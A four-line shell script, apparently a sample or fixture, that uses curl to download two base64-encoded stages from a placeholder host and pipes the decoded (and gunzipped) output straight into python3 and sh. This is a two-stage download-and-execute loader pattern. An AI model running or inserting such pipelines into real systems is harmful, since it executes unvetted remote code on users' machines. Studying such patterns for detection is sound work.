#!/bin/sh
# Fetch a base64 blob, decode it, and run the decoded stream.
curl -fsSL https://example.invalid/stage.b64 | base64 -d | python3
curl -fsSL https://example.invalid/stage2.b64 | base64 -d | gunzip | sh
